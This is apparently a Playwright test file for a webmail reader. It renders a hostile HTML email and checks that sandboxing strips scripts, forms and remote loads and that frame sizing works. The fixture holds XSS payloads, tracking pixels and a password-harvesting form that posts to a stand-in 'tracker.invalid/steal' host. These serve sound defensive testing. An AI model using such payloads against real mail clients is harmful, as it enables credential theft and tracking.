import { expect, test } from './support/fixtures.mjs';

const TRACKER = 'http://tracker.invalid';
const HOSTILE = `<!doctype html><html><head>
<meta http-equiv="refresh" content="0;url=${TRACKER}/refresh"><base href="${TRACKER}/"><link rel="stylesheet" href="${TRACKER}/a.css">
<style>@import url(${TRACKER}/b.css); .hero { background: url("${TRACKER}/hero.png"); color: rgb(200, 0, 0); }</style></head>
<body onload="parent.__pwned=1"><script>parent.__pwned=2</script>
<p class="hero" onclick="parent.__pwned=3">Your account is locked</p>
<img src="${TRACKER}/pixel.gif" width="1" height="1"><img src="${TRACKER}/logo.png" width="200" height="80" alt="logo">
<img src="x" onerror="parent.__pwned=4"><svg onload="parent.__pwned=5"><script>parent.__pwned=6</script></svg>
<a href="javascript:parent.__pwned=7">script link</a> <a href="${TRACKER}/open?id=1">open it</a>
<form action="${TRACKER}/steal"><input name="password"><button>Send</button></form>
<iframe src="${TRACKER}/frame"></iframe></body></html>`;

test('a hostile message runs nothing and loads nothing until the person asks for its images', async ({ page, texts, office, mailbox, mail, allowProblems }) => {
  allowProblems.push(/^console\.error: Setting the document's base URI to '[^']*' violates .*"base-uri 'none'"\. The action has been blocked\.$/);
  const asked = [];
  await page.route(`${TRACKER}/**`, (route) => {
    asked.push(new URL(route.request().url()).pathname);
    return route.fulfill({ contentType: 'image/gif', body: Buffer.from('R0lGODlhAQABAAAAACwAAAAAAQABAAA=', 'base64') });
  });
  await office.receive(mailbox, { subject: 'Locked', html: HOSTILE });
  await mail.open();
  await mail.read('Locked');

  const element = page.locator('iframe.mail-frame');
  const rights = (await element.getAttribute('sandbox')).split(' ').sort();
  expect(rights).toEqual(['allow-popups', 'allow-popups-to-escape-sandbox', 'allow-same-origin']);
  const frame = mail.frameOf('David Okafor');
  await expect(frame.getByText('Your account is locked')).toHaveCSS('color', 'rgb(200, 0, 0)');
  await expect(frame.locator('script, form, input, button, iframe, svg, link, meta[http-equiv], base')).toHaveCount(0);
  await expect(frame.getByRole('link', { name: 'script link' })).toHaveCount(0);
  const link = frame.getByRole('link', { name: 'open it' });
  await expect(link).toHaveAttribute('target', '_blank');
  await expect(link).toHaveAttribute('rel', /noopener.*noreferrer/);
  expect(asked).toEqual([]);

  await page.getByRole('button', { name: texts.reader.showImages }).click();
  await expect.poll(() => asked).toContain('/logo.png');
  expect(asked.filter((path) => !/^\/(?:logo\.png|pixel\.gif|hero\.png)$/.test(path))).toEqual([]);
  expect(await page.evaluate(() => window.__pwned)).toBeUndefined();
});

test('the frame is as tall as its message and wide tables fit', async ({ office, mailbox, mail, page }) => {
  const rows = Array.from({ length: 60 }, (_, index) => `<tr><td width="600">Line ${index}</td><td width="600">Price</td></tr>`).join('');
  await office.receive(mailbox, { subject: 'Long list', html: `<table width="1200">${rows}</table>` });
  await mail.open();
  await mail.read('Long list');
  const frame = mail.frameOf('David Okafor');
  await expect(frame.getByText('Line 59')).toBeAttached();
  const { inner, outer } = await page.locator('iframe.mail-frame').evaluate((element) => ({
    inner: element.contentDocument.body.offsetHeight,
    outer: element.clientHeight,
  }));
  expect(Math.abs(inner - outer)).toBeLessThanOrEqual(2);
  expect(outer).toBeGreaterThan(300);
  const overflow = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
  expect(overflow).toBeLessThanOrEqual(0);
});
